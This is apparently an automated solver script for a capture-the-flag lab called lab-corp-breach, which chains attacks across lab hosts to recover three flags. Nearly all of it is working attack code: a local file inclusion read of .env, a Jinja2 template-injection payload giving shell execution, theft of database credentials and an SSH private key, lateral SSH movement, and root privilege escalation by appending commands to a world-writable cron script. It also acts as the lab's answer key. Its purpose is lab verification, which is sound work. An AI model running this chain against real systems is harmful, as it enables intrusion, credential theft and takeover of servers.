#!/usr/bin/env python3
"""Automated solvability check for lab-corp-breach.

Runs inside the attackbox (on the `dmz` network only). It never talks to db/admin directly: every
internal action is driven through code execution on the web host, which straddles dmz+internal.

Contract (set by the orchestrator):
  TARGET_HOST     the entry host name (`web`)
  TARGET_PORTS    JSON [{host, port, protocol, label}, ...]
  EXPECTED_FLAGS  JSON {flag_name: value} for every DYNAMIC flag

Intended path (exit 0 only if all three flags match):
  LFI /download?file=.env  -> web flag + DB creds
  SSTI /dev/render?tpl=     -> RCE as www-data on web
  psql -h db (leaked creds) -> db flag + ops SSH private key
  ssh -i key ops@admin      -> append to world-writable root cron script -> root flag
"""
import base64
import json
import os
import re
import sys
import time
import urllib.parse
import urllib.request

HOST = os.environ["TARGET_HOST"]
EXPECTED = json.loads(os.environ.get("EXPECTED_FLAGS", "{}"))
PORTS = json.loads(os.environ.get("TARGET_PORTS", "[]"))
HTTP = next((p["port"] for p in PORTS if p["protocol"] == "http"), 80)
BASE = f"http://{HOST}:{HTTP}"


def log(msg):
    print(f"[solve] {msg}", flush=True)


def http_get(path):
    for _ in range(30):  # the portal may still be starting
        try:
            with urllib.request.urlopen(BASE + path, timeout=10) as r:
                return r.read().decode(errors="replace")
        except urllib.error.HTTPError as e:
            return e.read().decode(errors="replace")
        except Exception as e:  # noqa: BLE001
            log(f"waiting for portal: {e}")
            time.sleep(2)
    raise SystemExit("portal never responded")


def lfi(path):
    return http_get("/download?file=" + urllib.parse.quote(path))


def rce(cmd):
    """Run a shell command as www-data on web via Jinja2 SSTI; return combined output.

    The command is base64-wrapped so no quoting leaks into the template.
    """
    b64 = base64.b64encode(cmd.encode()).decode()
    inner = f"echo {b64}|base64 -d|sh 2>&1"
    tpl = "{{lipsum.__globals__['os'].popen(" + repr(inner) + ").read()}}"
    return http_get("/dev/render?tpl=" + urllib.parse.quote(tpl))


def main():
    found = {}

    log("foothold: LFI on /download -> read /app/.env")
    env = lfi(".env")
    kv = dict(re.findall(r"^(\w+)=(.*)$", env, re.M))
    found["web"] = kv.get("FLAG_WEB_PROOF", "")
    log(f"web flag from .env: {found['web']!r}")
    db_pw = kv.get("DB_PASSWORD", "")
    if not db_pw:
        log("no DB password leaked; aborting")
        return 1

    log("RCE on web via SSTI; verifying code execution")
    who = rce("id -un").strip()
    log(f"running as: {who!r}")

    log("pivot: psql -h db with the leaked creds")
    psql = (
        f"PGPASSWORD={db_pw} psql -h db -U corp_app -d corp -t -A -c "
        "\"SELECT value FROM secrets WHERE name='db_flag'\""
    )
    found["db"] = rce(psql).strip()
    log(f"db flag: {found['db']!r}")

    log("loot: ops SSH private key from the admins table")
    getkey = (
        f"PGPASSWORD={db_pw} psql -h db -U corp_app -d corp -t -A -c "
        "\"SELECT ssh_key FROM admins WHERE username='ops'\" "
        "> /tmp/ops_key && chmod 600 /tmp/ops_key && wc -l < /tmp/ops_key"
    )
    log(f"key written to web:/tmp/ops_key ({rce(getkey).strip()} lines)")

    ssh_base = (
        "ssh -i /tmp/ops_key -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        "-o LogLevel=ERROR -o ConnectTimeout=10 ops@admin"
    )
    log("pivot: ssh ops@admin and check access")
    log(f"admin id: {rce(ssh_base + ' id -un').strip()!r}")

    log("privesc: append to the world-writable root cron script, wait for cron")
    # The cron job runs backup.sh as root every minute; have it copy the flag out, readable by ops.
    payload = "cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt"
    inject = (
        f"{ssh_base} "
        + repr(f"echo '{payload}' >> /opt/backup/backup.sh")
    )
    rce(inject)
    for i in range(14):  # up to ~70s for the next cron tick
        time.sleep(5)
        out = rce(f"{ssh_base} 'cat /tmp/root_flag.txt 2>/dev/null'").strip()
        if out:
            found["root"] = out
            log(f"root flag after {5 * (i + 1)}s: {out!r}")
            break
    else:
        log("cron privesc did not yield the root flag in time")

    ok = bool(EXPECTED)
    for name, want in EXPECTED.items():
        got = found.get(name)
        if got != want:
            ok = False
        log(f"flag {name}: {'OK' if got == want else 'MISMATCH'}")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
